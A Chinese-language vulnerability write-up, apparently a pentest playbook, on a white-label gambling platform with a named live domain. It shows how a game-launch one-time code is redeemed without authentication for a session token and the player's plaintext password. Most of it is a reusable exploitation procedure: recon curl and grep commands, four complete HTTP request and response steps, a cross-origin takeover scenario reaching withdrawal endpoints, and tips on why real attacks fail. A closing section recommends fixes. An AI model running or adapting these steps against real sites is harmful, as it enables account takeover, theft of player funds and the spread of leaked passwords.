# zzpk 白标平台游戏 SSO OTP（&ot=）→ 未认证兑换完整平台会话 + 回显明文登录口令

> 面向：zzpk 系白标博彩/游戏平台（ThinkPHP 6 多租户后端 + Vue3/Vite SPA，tpl23 模板；实测租户 30005 / `666rs8ie.com`）。所有沿用同模板的前端域（轮换域、渠道域）先按第 0 步复测，链路一致即可套用。

## 1. 根因（三个缺陷叠加）

1. **OTP 本来就交给第三方页面**：前端游戏启动函数 `goDown` 在玩家点击任意游戏时，用玩家会话调 `POST /api/user/getOneTimeCode` 取 32 位 `code`，然后拼成 `<游戏URL>&tt=..&pp=<手机号>&ot=<code>` 交给第三方游戏页，并 `copyText` 写入剪贴板。也就是说 `ot` 必然暴露给第三方游戏页 / 剪贴板 / Referer。

2. **OTP 兑换端点完全无鉴权**：`POST /api/user/getTk` 只校验 `{otp, fp}` 二元组，**不需要 Access-Token / Authorization / Cookie**，直接返回该 OTP 所属玩家的 `refresh_token`，并把 OTP 记录里的 `user_account` 原样回显 —— 其中 `phonePwd` 是该玩家的**明文登录口令**。

3. **OTP refresh_token 可换正式会话**：`POST /api/user/refreshToken` 接受这种 32 位 OTP refresh_token（与登录接口返回的 64 位会话 refreshToken 不同型），换出正式平台 `access_token`，即 **ot 等价于完整平台会话凭据**。

关于 `fp`：
- 它只是「签发时与兑换时取值一致」的**等值比对**。实测签发时填任意字符串（如 `cafebabe…`），兑换时填同一串即成功；填不同串返回空。
- 因此真实攻击者不需要什么「设备指纹」秘密：算法在前端 JS 明文（`CryptoJS.SHA256([screen.width, screen.height, devicePixelRatio, navigator.language, Intl.DateTimeFormat().resolvedOptions().timeZone].join("|"))`），游戏页运行在受害者浏览器内，取值天然一致。
- **错误 fp 不消耗 OTP**，可反复重试。

补充实测：`getOneTimeCode` 请求体里的 `password` 字段实测填错误值仍照常返回 code（该字段不参与校验），即攻击链不依赖知道口令。

## 2. 前置条件

- 受害者为已登录玩家，并在站内发起过任意游戏（前端 `goDown` 已产出 `ot`）。
- 攻击者/第三方游戏页持有该 `ot`（游戏启动 URL 参数、剪贴板、Referer、日志）。
- 目标域 HTTPS 可达；请求头需带 `Host: <域>` 与 `Front-Host: <域>`（租户由前端头决定）。
- `getTk` 与 `refreshToken` 均无鉴权，且响应头 `Access-Control-Allow-Origin: *`，跨源可直调。

## 3. 第 0 步：判定目标是否走这条链路（零凭据静态判定）

```bash
# 取前端主 bundle，搜游戏启动函数与 OTP 拼接
curl -sk --noproxy '*' 'https://<HOST>/' -o idx.html
grep -oE 'src="[^"]+\.js"' idx.html | sort -u
grep -oE '.{120}getOneTimeCode.{200}' *.js
grep -oE '.{160}&ot=.{160}' *.js
grep -oE '.{140}getStableFingerprint.{200}' *.js
```

命中特征（等价代码，变量名以实际 bundle 为准）：

```js
i = await getOneTimeCodeApi({ fingerprint: getStableFingerprint(), password: q, type: V });
K = e + "&tt=" + ... + "&pp=" + ... + "&ot=" + i.data.code;
window.open(K);
copyText(K);
// getStableFingerprint() = CryptoSHA256([screen.width, screen.height,
//   devicePixelRatio, navigator.language, Intl时区].join("|"))
```

## 4. 复现四步（全部使用自控账号）

### 4.1 用玩家会话取 OTP

```http
POST /api/user/getOneTimeCode HTTP/1.1
Host: <HOST>
Content-Type: application/json
Front-Host: <HOST>
Access-Token: <受害者 accessToken>

{"fingerprint":"<任意字符串，如 cafebabe...>","password":"x","type":0,"ts":<毫秒>,"sign":"<前端算法签名>"}
```

```json
HTTP 200
{"code":1,"data":{"code":"<32hex OTP>"},"msg":"success"}
```

> `ts`/`sign` 按前端算法生成（签名 key 明文内嵌在 bundle，可从 JS 现场提取）；`password` 实测不影响签发。

### 4.2 无登录态兑换 OTP（核心）

```http
POST /api/user/getTk HTTP/1.1
Host: <HOST>
Content-Type: application/json
Front-Host: <HOST>
（无 Access-Token / Authorization / Cookie）

{"otp":"<32hex OTP>","fp":"<与 4.1 完全一致的字符串>"}
```

```json
HTTP 200
{"token":"<32hex OTP>",
 "refresh_token":"<32hex>",
 "user_account":"{\"type\":0,\"phone_prefix\":\"\",\"phone\":\"<PHONE>\",\"phonePwd\":\"<REDACTED>\"}"}
```

负控（同 otp，fp 给别的值）：

```json
{"token":"","refresh_token":"","user_account":{}}
```

> OTP 不被消耗，可继续用正确 fp 兑换 —— 攻击者可无成本试错。

### 4.3 OTP refresh_token 换正式平台会话

```http
POST /api/user/refreshToken HTTP/1.1
Host: <HOST>
Content-Type: application/json
Front-Host: <HOST>
（无 Access-Token / Authorization）

{"refresh_token":"<4.2 拿到的 32hex>"}
```

```json
HTTP 200
{"code":1,"data":{"access_token":"<32hex>","refresh_token":"<64hex>"},"msg":""}
```

### 4.4 会话验活（必做）

```http
POST /api/user/getUserInfo HTTP/1.1
Host: <HOST>
Content-Type: application/json
Front-Host: <HOST>
Access-Token: <4.3 换出的 access_token>

{}
```

```json
HTTP 200
{"code":1,"data":{"user_id":<UID>,"username":"<PHONE>","phone":"<PHONE>","balance":0,"currency_symbol":"Rs",...}}
```

负控：随机 32hex token → `{"code":4,"data":[],"msg":"Access-Token expire"}`。正负控必须成对出现，否则 200 可能只是网关兜底。

## 5. 真实攻击面（第三方游戏页视角）

1. 受害者在平台上点某个第三方游戏，浏览器跳到 `<游戏URL>&tt=..&pp=..&ot=<code>`；
2. 游戏页脚本在受害者浏览器里取 `screen.width/height`、`devicePixelRatio`、`navigator.language`、`Intl` 时区，算 `fp`；
3. 跨源 `fetch` 直调 `POST /api/user/getTk` 与 `POST /api/user/refreshToken`（CORS 允许 `*`），拿到 `access_token`；
4. 用该 token 调 `getUserInfo` 自证身份，之后可按业务能力继续调 `bindWallet` / `withdraw` 等资金类写接口。

全程无口令、无短信验证码，受害者无感知。

## 6. 判据汇总

| # | 观察点 | 通过判据 |
|---|---|---|
| 1 | bundle | 存在 `getOneTimeCode` + `&ot=` 拼接进游戏 URL（OTP 按设计外发） |
| 2 | getTk 正控 | 无任何 token 头，`{otp, fp}` 正确 → 200 且 `refresh_token` 为 32hex |
| 3 | getTk 负控 | 同 otp、fp 不同 → `refresh_token` 为空且 OTP 仍可复用 |
| 4 | 泄露面 | 响应 `user_account` 中出现 `phonePwd` 明文（证明 OTP 记录存明文口令） |
| 5 | 换会话 | `refreshToken` 无鉴权接受该 32hex → 200 + 新 `access_token` |
| 6 | 归属 | `getUserInfo` 返回的 `user_id/phone` 与受害者本人一致（建议两账号对称验证） |

## 7. 常见失败原因

1. **fp 不一致**：兑换时必须与 `getOneTimeCode` 提交的字符串逐字节相同；真实攻击时按前端算法复算，注意 DPR 为浮点、时区用 `Intl.DateTimeFormat().resolvedOptions().timeZone`。
2. **缺 `Front-Host` 头**：不带该头会走错租户或直接被拒；`Host` 与 `Front-Host` 都填目标前端域。
3. **`ts/sign` 未按前端算法生成**：`getOneTimeCode` 需要签名（部分 `/api/user/*` 路由在 whiteList 免签，但此路由实测需签）；key 从当前 bundle 现场提取，别用旧版本。
4. **拿错 refresh_token 类型**：登录接口返回的是 64 位会话 refreshToken，`getTk` 返回的是 32 位 OTP refresh_token；后者才是本条入口（两者都被 refreshToken 接口接受，但前者需要先有口令）。
5. **OTP 过期**：`getOneTimeCode` 产出的 code 有时效，必须即时兑换；过期就重新触发一次游戏启动。
6. **`getUserInfo` 返回 code:4**：token 无效/过期/换错租户头；务必做负控对照。
7. **目标站点未走第三方游戏 SSO**（无 `&ot=` 流程）→ 本条不适用，别硬套。

## 8. 已证否的相邻假设（同任务实测排除）

- **「用 phone/account 参数指定他人号码换取 OTP」不成立**：OTP 恒绑定调用者账号（getOneTimeCode 依赖调用者 Access-Token），无法直接给任意手机号签发 OTP。
- 因此本条的确认链路是「OTP 外发给第三方 → 无鉴权兑换 → 会话接管 + 明文口令泄露」，而不是「任意号码取 OTP」。

## 9. 影响

- 任意第三方游戏页 / 持有游戏启动 URL 的一方（含恶意游戏供应商、被入侵的第三方页、URL 泄露场景）可无口令接管玩家平台账号。
- 明文 `phonePwd` 回显还会导致跨站撞库与客服侧凭据扩散。
- 接管后可继续走资金链路（`bindWallet` / `setWithdrawPassword` / `withdraw`），属资金级风险。

## 10. 修复建议

1. `getTk` 必须绑定发起端会话/一次性票据（如短 TTL + 单次消费 + 与 Access-Token 或服务端 side-channel 绑定），不得仅凭 `{otp, fp}` 公开兑换；
2. `refreshToken` 接口应区分 token 类型，拒绝游戏 SSO 的 OTP refresh_token 换正式平台会话；
3. `user_account` 不得存/回显明文口令（改存 hash），响应中彻底移除 `phonePwd`；
4. OTP 一次使用即失效，失败尝试计数并作废（避免 fp 试错）；
5. 收紧 CORS，`Access-Control-Allow-Origin` 不应为 `*`；
6. 第三方游戏回调改为服务端换取 + 短时票据，`ot` 不落 URL/剪贴板。